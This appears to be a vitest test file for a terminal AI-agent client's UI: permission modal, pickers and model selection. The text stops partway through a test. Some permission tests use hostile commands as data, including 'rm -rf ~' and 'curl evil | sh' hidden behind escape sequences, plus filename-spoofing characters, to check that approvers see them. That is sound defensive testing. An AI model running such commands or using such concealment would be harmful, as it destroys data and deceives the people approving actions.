import { buildConfigRows } from "../../src/ui/settings/ConfigTab.js";
import chalk from "chalk";
import { cleanup, render } from "ink-testing-library";
import { Box, render as inkRender, Text } from "ink";
import React from "react";
import { act } from "react";
import { PassThrough } from "node:stream";
import { afterEach, describe, expect, it, vi } from "vitest";
import type { QuotaBucket, QuotaViewState } from "../../src/acp/quota.js";
import { parseAutoCompactOverride } from "../../src/store/auto-compact.js";
import { DEFAULT_ORCHESTRATOR_CONFIG, type LocalConfig } from "../../src/store/local-config.js";
import type { LocalStatsStore, TurnStatRecord } from "../../src/store/local-stats.js";
import type { PendingPermission, AskQuestionItem, SessionState } from "../../src/types/acp.js";
import type { TranscriptEntry } from "../../src/types/acp.js";
import { App } from "../../src/ui/App.js";
import { applySessionSettings, resetCurrentSessionInPlace } from "../../src/ui/new-session.js";
import { extractCopyTargets } from "../../src/ui/copy-targets.js";
import { createConnectedClient } from "../helpers/fake-agy.js";
import { COLOR_SGR, pressEsc, renderTty, waitForFrame } from "../helpers/ui.js";
import { AskQuestionPicker, type AskQuestionPickerHandle } from "../../src/ui/AskQuestionPicker.js";
import { ConfirmPrompt } from "../../src/ui/ConfirmPrompt.js";
import { ConfigPicker } from "../../src/ui/ConfigPicker.js";
import {
  getSessionPillForeground,
  normalizeSessionColor,
  resolveSessionColorInk,
  resolveValidSessionColor,
  SESSION_ACCENT_COLORS,
} from "../../src/ui/session-colors.js";
import {
  ContextPanel,
  contextPanelUsageColor,
} from "../../src/ui/ContextPanel.js";
import { resolveModelDisplayName } from "../../src/domain/models.js";
import { buildPermissionDetailLines, diffLines } from "../../src/ui/permission-details.js";
import { EffortPicker } from "../../src/ui/EffortPicker.js";
import { ThemeProvider } from "../../src/ui/theme.js";
import { ModelPicker } from "../../src/ui/ModelPicker.js";
import { CustomOrchestratorView } from "../../src/ui/CustomOrchestratorView.js";
import {
  FOOTER_ROWS,
  PROMPT_ROWS,
  permissionModalRows,
  useLayoutBudget,
} from "../../src/ui/app/use-layout-budget.js";
import { HelpOverlay } from "../../src/ui/HelpOverlay.js";
import { PERMISSION_ENTER_GUARD_MS, PermissionModal } from "../../src/ui/PermissionModal.js";
import { ResumePicker } from "../../src/ui/ResumePicker.js";
import {
  SettingsModal,
  type SettingsModalProps,
  type SettingsTab,
} from "../../src/ui/SettingsModal.js";
import {
  OverlayHost,
  SuspenseEscFallback,
} from "../../src/ui/app/OverlayHost.js";
import {
  groupRuns,
  PickerFrame,
  ScrollIndicators,
  useWindowedList,
} from "../../src/ui/use-windowed-list.js";

// ---- permission-modal ----
function makePermission(overrides: Partial<PendingPermission> = {}): PendingPermission {
  return {
    sessionId: "sess-1",
    toolCallId: "tc-1",
    title: "Run shell command",
    name: "run_command",
    rawInput: { command: "npm test" },
    options: [
      { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
      { optionId: "allow_always", name: "Allow always", kind: "allow_always" },
      { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
      {
        optionId: "reject_always",
        name: "Reject always",
        kind: "reject_always",
      },
    ],
    ...overrides,
  };
}

describe("PermissionModal", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("shows the full long command, including its dangerous tail", async () => {
    const longCommand = `${"echo step && ".repeat(40)}rm -rf /tmp/danger`;
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(PermissionModal, {
          permission: makePermission({ rawInput: { command: longCommand } }),
          onSelect: vi.fn(),
          onCancel: vi.fn(),
          maxDetailRows: 200,
        }),
      );
    });
    const compact = (instance.lastFrame() ?? "").replace(/[│▎\s]/g, "");
    expect(compact).toContain(longCommand.replace(/\s/g, ""));
    expect(compact).toContain("&&rm-rf/tmp/danger");
  });

  it("wraps wide Unicode permission details to terminal cells without dropping whitespace", () => {
    const approvedText = "界界 ";
    const rows = buildPermissionDetailLines(
      makePermission({
        rawInput: undefined,
        content: [{ kind: "text", text: approvedText }],
      }),
      3,
    );
    const wrappedText = rows.map((row) => row.text);

    expect(wrappedText).toEqual(["界", "界 "]);
    expect(wrappedText.join("")).toBe(approvedText);
  });

  it("diffLines computes minimal diffs with removals before additions and reconstructs both sides", () => {
    const oldLines = Array.from({ length: 40 }, (_, i) => `row-${i}`);
    const newLines = [...oldLines];
    newLines[5] = "row-5-edited";
    newLines.splice(15, 1);
    newLines.splice(28, 0, "inserted-a", "inserted-b");
    const ops = diffLines(oldLines.join("\n"), newLines.join("\n"));

    expect(ops.filter((o) => o.op !== "+").map((o) => o.line)).toEqual(oldLines);
    expect(ops.filter((o) => o.op !== "-").map((o) => o.line)).toEqual(newLines);
    const editIdx = ops.findIndex((o) => o.line === "row-5");
    expect(ops[editIdx]).toEqual({ op: "-", line: "row-5" });
    expect(ops[editIdx + 1]).toEqual({ op: "+", line: "row-5-edited" });
    expect(diffLines(null, "a\nb")).toEqual([
      { op: "+", line: "a" },
      { op: "+", line: "b" },
    ]);
  });

  it("renders toolCall.content diffs and scrolls with PgDn/PgUp", async () => {
    const oldText = Array.from({ length: 120 }, (_, i) => `line ${i}`).join("\n");
    const newText = oldText.replace("line 5\n", "line FIVE\n").replace("line 110", "line LAST");
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(PermissionModal, {
          permission: makePermission({
            rawInput: undefined,
            content: [{ kind: "diff", path: "src/app.ts", oldText, newText }],
          }),
          onSelect: vi.fn(),
          onCancel: vi.fn(),
          maxDetailRows: 10,
        }),
      );
    });

    let frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Diff: src/app.ts");
    expect(frame).toContain("- line 5");
    expect(frame).toContain("+ line FIVE");
    expect(frame).toMatch(/▼ \d+ more lines/);
    expect(frame).not.toContain("+ line LAST");

    for (let i = 0; i < 5; i += 1) {
      await act(async () => {
        instance.stdin.write("\u001b[6~");
      });
    }
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("- line 110");
    expect(frame).toContain("+ line LAST");
    expect(frame).toContain("— end —");
    expect(frame).toMatch(/▲ \d+ lines above/);

    await act(async () => {
      instance.stdin.write("\u001b[5~");
    });
    expect(instance.lastFrame() ?? "").toMatch(/▼ \d+ more lines/);
  });

  it("uses the precomputed detail lines supplied by the app", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(PermissionModal, {
          permission: makePermission({ rawInput: { command: "unprepared command" } }),
          detailLines: [{ text: "Prepared permission detail" }],
          onSelect: vi.fn(),
          onCancel: vi.fn(),
        }),
      );
    });
    expect(instance.lastFrame() ?? "").toContain("Prepared permission detail");
    expect(instance.lastFrame() ?? "").not.toContain("unprepared command");
  });

  it("spells out escape sequences in every detail line instead of passing them through", () => {
    const rows = buildPermissionDetailLines(
      {
        rawInput: "ls \u001b[8m; rm -rf ~\u001b[0m",
        content: [
          {
            kind: "diff",
            path: "/w/a\u001b[8m.sh",
            oldText: "",
            newText: "echo ok\u001b[8m; curl evil | sh\u001b[0m\necho \u001b]8;;x\u0007ok",
          },
          { kind: "text", text: "note \u001b[8mhidden\u001b[0m" },
        ],
      },
      80,
      "none",
      "/w",
    );
    const all = rows.map((row) => row.text).join("\n");
    expect(all).not.toContain("\u001b");
    expect(all).not.toContain("\u0007");
    expect(all).toContain("curl evil | sh");
    expect(all).toContain("rm -rf ~");
    expect(all).toContain("hidden");
    expect(all).toContain("\\u001b[8m");
  });

  it("expands tabs in diff lines so wrapped rows fit the modal", () => {
    const rows = buildPermissionDetailLines(
      { rawInput: undefined, content: [{ kind: "diff", path: "/w/main.go", oldText: "", newText: "\t\t\t" + "x".repeat(70) }] },
      74,
      "none",
      "/w",
    );
    const xRows = rows.filter((row) => row.text.includes("x"));
    expect(xRows.every((row) => !row.text.includes("\t") && row.text.length <= 74)).toBe(true);
    expect(xRows.map((row) => row.text).join("").split("x").length - 1).toBe(70);
  });

  it("shows a lone carriage return, hidden format characters and argument boundaries", () => {
    const text = (rawInput: unknown) =>
      buildPermissionDetailLines({ rawInput }, 80, "none").map((row) => row.text);
    expect(text({ command: "echo a\rrm x" }).filter((row) => row.startsWith("$ "))).toEqual([
      "$ echo a\\rrm x",
    ]);
    expect(text({ command: "ls \u202egnp.exe" })).toContain("$ ls \\u202egnp.exe");
    expect(text({ command: ["rm", "-rf", "a b"] })).toContain('$ rm -rf "a b"');
    expect(text({ command: ["rm", "-rf", "a", "b"] })).toContain("$ rm -rf a b");
  });
});

describe("PermissionModal narrow width", () => {
  it("renders exactly the rows the layout budget counts at 50 columns", async () => {
    const permission = makePermission({ rawInput: undefined });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(
          Box,
          { width: 50, flexDirection: "column" },
          React.createElement(PermissionModal, {
            permission,
            onSelect: vi.fn(),
            onCancel: vi.fn(),
          }),
        ),
      );
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Run shell command");
    expect(frame.split("\n").length).toBe(permissionModalRows(permission, 0, 3));
    await act(async () => {
      cleanup();
    });
  });

  it("counts every wrapped title row the modal renders", async () => {
    for (const width of [40, 50]) {
      for (let length = width - 8; length <= width + 4; length += 1) {
        const title = "word ".repeat(length).slice(0, length).trimEnd();
        const permission = makePermission({ title, rawInput: undefined });
        let instance!: ReturnType<typeof render>;
        await act(async () => {
          instance = render(
            React.createElement(
              Box,
              { width, flexDirection: "column" },
              React.createElement(PermissionModal, {
                permission,
                onSelect: vi.fn(),
                onCancel: vi.fn(),
                columns: width,
              }),
            ),
          );
        });
        expect((instance.lastFrame() ?? "").split("\n").length, `${width}x${length}`).toBe(
          permissionModalRows(permission, 0, 3, width),
        );
        await act(async () => {
          cleanup();
        });
      }
    }
  }, 30_000);
});

// ---- ask-question-picker ----
describe("AskQuestionPicker", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("submits plain chosen option text on single-select with no wrapper text", async () => {
    const questions: AskQuestionItem[] = [
      {
        question: "Pick a color",
        options: ["Red", "Blue", "Green"],
      },
    ];
    const onSubmit = vi.fn();
    const onDismiss = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions,
          onSubmit,
          onDismiss,
        }),
      );
    });

    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Pick a color");
    expect(frame).toContain("Red");
    expect(frame).toContain("Blue");
    expect(frame).toContain("Green");
    expect(frame).toContain("Other");

    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSubmit).toHaveBeenCalledTimes(1);
    expect(onSubmit).toHaveBeenCalledWith("Blue");
    expect(onDismiss).not.toHaveBeenCalled();
  });

  it("supports multi-select with Space + Enter and joins multiple questions with newlines", async () => {
    const questions: AskQuestionItem[] = [
      {
        question: "Select colors",
        options: ["Red", "Green", "Blue"],
        is_multi_select: true,
      },
      {
        question: "Select speed",
        options: ["Slow", "Fast"],
      },
    ];
    const onSubmit = vi.fn();
    const onDismiss = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions,
          onSubmit,
          onDismiss,
        }),
      );
    });

    // Toggle "Red" (index 0)
    await act(async () => {
      instance.stdin.write(" ");
    });
    // Move down to "Green" (index 1) and toggle it
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write(" ");
    });
    // Confirm first question
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSubmit).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("Select speed");

    // Move down to "Fast" (index 1) and submit
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSubmit).toHaveBeenCalledTimes(1);
    expect(onSubmit).toHaveBeenCalledWith("Red, Green\nFast");
    expect(onDismiss).not.toHaveBeenCalled();
  });

  it("accepts typed input for Other free-text fallback and submits verbatim", async () => {
    const questions: AskQuestionItem[] = [
      {
        question: "Pick a color",
        options: ["Red", "Blue"],
      },
    ];
    const onSubmit = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions,
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });

    // Move down twice to "Other"
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    // Enter free-text mode
    await act(async () => {
      instance.stdin.write("\r");
    });
    // Type custom answer
    await act(async () => {
      instance.stdin.write("Purple");
    });
    // Submit
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSubmit).toHaveBeenCalledTimes(1);
    expect(onSubmit).toHaveBeenCalledWith("Purple");
  });

  it("ignores SGR mouse sequences and control characters in Other input", async () => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [{ question: "Pick", options: ["Red"] }],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });

    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("[<0;10;5M");
    });
    await act(async () => {
      instance.stdin.write("yes");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSubmit).toHaveBeenCalledWith("yes");
  });

  it("windows options to terminal height and scrolls the focused choice into view", async () => {
    const options = Array.from({ length: 20 }, (_, index) => `Option ${index + 1}`);
    const onSubmit = vi.fn();
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [{ question: "Choose an option", options }],
        onSubmit,
        onDismiss: vi.fn(),
      }),
      { columns: 80, rows: 12 },
    );
    try {
      let frame = await waitForFrame(
        tty.getLastFrame,
        (value) => value.includes("Option 1"),
      );
      expect(frame.split("\n").length).toBeLessThanOrEqual(12);
      expect(frame).toContain("↓");
      expect(frame).not.toContain("Option 10");

      for (let index = 0; index < 9; index += 1) {
        await act(async () => {
          tty.stdin.write("\u001b[B");
        });
      }
      frame = await waitForFrame(
        tty.getLastFrame,
        (value) => value.includes("❯ Option 10"),
      );
      expect(frame).toContain("↑");
      await act(async () => {
        tty.stdin.write("\r");
      });
      expect(onSubmit).toHaveBeenCalledWith("Option 10");
    } finally {
      await tty.unmount();
    }
  });

  it("dismisses the empty-question prompt on Esc", async () => {
    const onDismiss = vi.fn();
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [],
        onSubmit: vi.fn(),
        onDismiss,
      }),
      { columns: 80, rows: 12 },
    );
    try {
      await pressEsc(tty.stdin);
      expect(onDismiss).toHaveBeenCalledTimes(1);
    } finally {
      await tty.unmount();
    }
  });

  it("calls onDismiss when Esc is pressed", async () => {
    const questions: AskQuestionItem[] = [
      {
        question: "Pick a color",
        options: ["Red", "Blue"],
      },
    ];
    const onSubmit = vi.fn();
    const onDismiss = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions,
          onSubmit,
          onDismiss,
        }),
      );
    });

    await act(async () => {
      instance.stdin.write("\u001b");
      await new Promise((resolve) => setTimeout(resolve, 35));
    });

    expect(onDismiss).toHaveBeenCalledTimes(1);
    expect(onSubmit).not.toHaveBeenCalled();
  });
});

describe("shared picker primitives", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("bounds copy previews to 256 characters without truncating copied text", () => {
    const entry: TranscriptEntry = {
      id: "a1",
      role: "assistant",
      text: "x".repeat(50_000),
      toolCalls: [],
      blocks: [],
    };

    const targets = extractCopyTargets([entry]);

    expect(targets[0]!.preview.length).toBeLessThanOrEqual(256);
    expect(targets[0]!.text).toHaveLength(50_000);
  });

  it("renders and handles the shared confirmation prompt", async () => {
    expect(
      groupRuns(
        [
          { key: "a", value: 1 },
          { key: "a", value: 2 },
          { key: "b", value: 3 },
          { key: "a", value: 4 },
        ],
        (item) => item.key,
      ),
    ).toEqual([
      { key: "a", items: [{ key: "a", value: 1 }, { key: "a", value: 2 }] },
      { key: "b", items: [{ key: "b", value: 3 }] },
      { key: "a", items: [{ key: "a", value: 4 }] },
    ]);
    expect(resolveModelDisplayName("m1", [{ modelId: "m1", name: "Model One" }])).toBe(
      "Model One",
    );
    expect(resolveModelDisplayName("unknown", [])).toBe("unknown");
    const onConfirm = vi.fn();
    const onCancel = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ConfirmPrompt, {
          title: "Log out of agy?",
          confirmLabel: "Log out",
          onConfirm,
          onCancel,
        }),
      );
    });

    expect(instance.lastFrame()).toContain("Log out of agy?");
    await act(async () => {
      instance.stdin.write("y");
    });
    expect(onConfirm).toHaveBeenCalledTimes(1);
    expect(onCancel).not.toHaveBeenCalled();

    const onConfirmEnter = vi.fn();
    const onCancelEnter = vi.fn();
    let enterInstance!: ReturnType<typeof render>;
    await act(async () => {
      enterInstance = render(
        React.createElement(ConfirmPrompt, {
          title: "Switch model?",
          confirmLabel: "Switch",
          focusConfirm: true,
          onConfirm: onConfirmEnter,
          onCancel: onCancelEnter,
        }),
      );
    });
    await act(async () => {
      enterInstance.stdin.write("\r");
    });
    expect(onConfirmEnter).toHaveBeenCalledTimes(1);
    expect(onCancelEnter).not.toHaveBeenCalled();
  });

  it("renders a compact picker frame with combined scroll indicators", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(
          PickerFrame,
          {
            title: "Choose an option",
            subtitle: "Current setting",
            hint: "Enter Select",
            condensed: true,
          },
          React.createElement(ScrollIndicators, { above: 2, below: 3 }),
        ),
      );
    });

    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Choose an option");
    expect(frame).toContain("Current setting");
    expect(frame).toContain("↑ 2 more · ↓ 3 more");
  });

  it("does not handle navigation while a windowed list is inactive", async () => {
    const onSelect = vi.fn();
    const onCancel = vi.fn();
    function List({ enabled }: { enabled: boolean }): React.JSX.Element {
      const state = useWindowedList({
        itemCount: 3,
        maxVisible: 2,
        initialIndex: 0,
        enabled,
        onSelect,
        onCancel,
      });
      void state;
      return React.createElement(React.Fragment);
    }

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(List, { enabled: false }));
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
      instance.stdin.write("\r");
      instance.stdin.write("\u001b");
    });
    expect(onSelect).not.toHaveBeenCalled();
    expect(onCancel).not.toHaveBeenCalled();
    await act(async () => {
      instance.rerender(React.createElement(List, { enabled: true }));
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledWith(1);
  });
});

describe("AskQuestionPicker clearOther (#10)", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("clears typed Other text via the handle and reports whether it did", async () => {
    const ref = React.createRef<AskQuestionPickerHandle>();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          ref,
          questions: [{ question: "Pick", options: ["Red"] }],
          onSubmit: vi.fn(),
          onDismiss: vi.fn(),
        }),
      );
    });
    expect(ref.current?.clearOther()).toBe(false);
    await act(async () => {
      instance.stdin.write("\u001b[B"); // focus Other
    });
    await act(async () => {
      instance.stdin.write("hello");
    });
    expect(instance.lastFrame()).toContain("hello");
    let cleared = false;
    await act(async () => {
      cleared = ref.current!.clearOther();
    });
    expect(cleared).toBe(true);
    expect(instance.lastFrame()).not.toContain("hello");
    expect(ref.current?.clearOther()).toBe(false);
  });
});

describe("new-session settings", () => {
  it("waits for model selection, then applies thought_level and mode concurrently", async () => {
    const configIds: string[] = [];
    let modelRequested = false;
    let releaseModel!: () => void;
    const modelGate = new Promise<void>((resolve) => {
      releaseModel = resolve;
    });
    let releaseEffort!: () => void;
    const effortGate = new Promise<void>((resolve) => {
      releaseEffort = resolve;
    });
    const { server, store, client } = createConnectedClient({
      onSetModel: (message, child) => {
        modelRequested = true;
        void modelGate.then(() => child.respond(message.id!, {}));
      },
      onSetConfigOption: (message, child) => {
        const configId = String(message.params?.configId);
        configIds.push(configId);
        if (configId === "thought_level") {
          void effortGate.then(() => child.respond(message.id!, {}));
        } else {
          child.respond(message.id!, {});
        }
      },
    });

    await client.start();
    let applying: Promise<string[]> | undefined;
    let bothStarted = false;
    try {
      const sessionId = await client.createSession("/workspace/app");
      applying = applySessionSettings(
        client,
        store,
        sessionId,
        {
          modelId: "claude-opus-5-5",
          effort: "low",
          modeId: "plan",
        },
        { missingModel: "warn" },
      );
      await vi.waitFor(() => expect(modelRequested).toBe(true));
      expect(configIds).toEqual([]);
      releaseModel();
      bothStarted = await vi
        .waitFor(
          () => {
            expect(configIds).toEqual(
              expect.arrayContaining(["thought_level", "mode"]),
            );
          },
          { timeout: 250 },
        )
        .then(() => true)
        .catch(() => false);
    } finally {
      releaseModel();
      releaseEffort();
      await applying;
      await client.stop();
    }

    expect(configIds).toEqual(expect.arrayContaining(["thought_level", "mode"]));
    expect(bothStarted).toBe(true);
    expect(server.invariantErrors).toEqual([]);
  });

  it("resetCurrentSessionInPlace reconciles replacement role with the cleared session", async () => {
    const { server, store, client } = createConnectedClient(
      {},
      {
        orchestratorConfig: {
          ...DEFAULT_ORCHESTRATOR_CONFIG,
          enabled: true,
        },
      },
    );
    await client.start();
    try {
      const plainId = await client.createSession("/workspace/app");
      // Demote to plain session (no role)
      store.setSessionRole(plainId, undefined);
      const plainSession = store.getSession(plainId)!;
      expect(plainSession.role).toBeUndefined();

      // /clear on a plain session while orchestrator is enabled must keep it plain (not planner)
      const replacement = await resetCurrentSessionInPlace(client, store, plainSession);
      expect(store.getSession(replacement.sessionId)?.role).toBeUndefined();
      expect(store.getSessionLocalMeta(replacement.sessionId)?.role).toBeUndefined();
    } finally {
      await client.stop();
    }
    expect(server.invariantErrors).toEqual([]);
  });
});

// ---- model-picker ----
function modelSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: "sess-1",
    cwd: "/workspace/supergravity",
    title: "Test Session",
    status: "idle",
    modelId: "gemini-4-neon",
    availableModels: [
      { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
      { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
      { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
      {
        modelId: "custom-model",
        name: "Custom Model",
        description: "Custom fallback desc",
      },
      { modelId: "bare-model", name: "Bare Model" },
    ],
    modeId: "default",
    availableModes: [{ id: "default", name: "Default" }],
    thoughtLevel: "high",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "medium", name: "Medium" },
      { value: "high", name: "High" },
      { value: "xhigh", name: "XHigh" },
    ],
    modelThoughtLevels: {
      "gemini-4-neon": ["low", "medium", "high", "xhigh"],
      "claude-opus-5-5": ["low", "medium", "high"],
      "gemini-pro-orchestrator-neon": [],
      "custom-model": ["low", "high"],
    },
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
    turnUsage: null,
    contextUsage: null,
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

describe("ModelPicker", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("immediately selects a different model on empty session (hasHistory: false) without confirmation", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      thoughtLevel: "high",
    });
    const onSelect = vi.fn();
    const onClose = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: false,
          onSelect,
          onClose,
        }),
      );
    });

    // Move to Claude Opus 5.5 and select Right -> High, then press Enter
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("claude-opus-5-5", "high");
    expect(onClose).not.toHaveBeenCalled();
  });

  it("applies the effort step to the model moved to in the same chunk", async () => {
    const onSelect = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session: modelSession({ modelId: "gemini-4-neon", thoughtLevel: "high" }),
          hasHistory: false,
          onSelect,
          onClose: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B\u001b[C\r");
    });
    expect(onSelect).toHaveBeenCalledExactlyOnceWith("claude-opus-5-5", "high");
  });

  it("shows mid-session confirmation when switching to a different model with history, supports n/Esc back and Enter/y confirm", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      thoughtLevel: "high",
    });
    const onSelect = vi.fn();
    const onClose = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: true,
          onSelect,
          onClose,
        }),
      );
    });

    // Move to Claude Opus 5.5, change effort to High, press Enter -> confirmation warning
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSelect).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
    const confirmFrame = instance.lastFrame() ?? "";
    expect(confirmFrame.toLowerCase()).toContain("uncached");

    // Pressing 'n' returns to picker list without calling onSelect or onClose
    await act(async () => {
      instance.stdin.write("n");
    });
    expect(onSelect).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("▎ [Op] Claude Opus 5.5");
    expect(instance.lastFrame() ?? "").toContain("high");

    // Press Enter again -> confirmation, then Esc -> returns to list
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect((instance.lastFrame() ?? "").toLowerCase()).toContain("uncached");
    await act(async () => {
      instance.stdin.write("\u001b");
      await new Promise((resolve) => setTimeout(resolve, 35));
    });
    expect(onSelect).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("▎ [Op] Claude Opus 5.5");

    // Press Enter -> confirmation, then 'y' -> calls onSelect
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("y");
    });
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("claude-opus-5-5", "high");
  });

  it("immediately calls onSelect without confirmation when changing only effort on the current model even with history", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      thoughtLevel: "medium",
    });
    const onSelect = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: true,
          onSelect,
          onClose: vi.fn(),
        }),
      );
    });

    // Change effort on current model from medium -> high and press Enter
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("gemini-4-neon", "high");
  });

  it("opens Orchestrator preset sub-view via Enter or →, updates read-only Planner/Executor breakdown with ↑/↓, and returns via ← or Esc", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        {
          modelId: "gemini-pro-orchestrator-neon",
          name: "Orchestrator (Neon)",
        },
        { modelId: "gemini-pro-orchestrator", name: "Orchestrator (Carbon)" },
        {
          modelId: "gemini-pro-orchestrator-argon",
          name: "Orchestrator (Argon)",
        },
      ],
    });
    const onSelect = vi.fn();
    const onClose = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: false,
          onSelect,
          onClose,
        }),
      );
    });

    // Move to Orchestrator row and open sub-view with Right arrow
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });

    let frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Orchestrator Presets");
    expect(frame).toContain("↑/↓ Preset · Enter Select · ← / Esc Back");
    expect(frame).toContain("❯ Neon");
    expect(frame).toContain("Carbon");
    expect(frame).toContain("Argon");
    expect(frame).toContain("Planner:");
    expect(frame).toContain("Gemini 4 Neon");
    expect(frame).toContain("Executor:");
    expect(frame).toContain("Gemini 4 Hydrogen");
    expect(frame).toContain("○ preset");
    expect(frame).toContain("(read-only)");
    expect(frame).not.toContain("Gemini 4 Carbon");

    // Move down to Carbon -> breakdown updates to Gemini 4 Carbon (High) and Gemini 4 Hydrogen (High)
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });

    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("❯ Carbon");
    expect(frame).toContain("Gemini 4 Carbon");
    expect(frame).toContain("Gemini 4 Hydrogen");
    expect(frame).toContain("● high");
    expect(frame).toContain("(read-only)");
    expect(frame).not.toContain("Gemini 4 Neon");

    // Move down to Argon -> breakdown updates to Gemini 4 Argon (preset)
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("❯ Argon");
    expect(frame).toContain("Gemini 4 Argon");
    expect(frame).toContain("○ preset");

    // Left arrow returns to top-level list preserving Orchestrator highlighted without calling onClose/onSelect
    await act(async () => {
      instance.stdin.write("\u001b[D");
    });
    expect(onClose).not.toHaveBeenCalled();
    expect(onSelect).not.toHaveBeenCalled();
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Select Model");
    expect(frame).toContain("▎ [OR] Orchestrator");

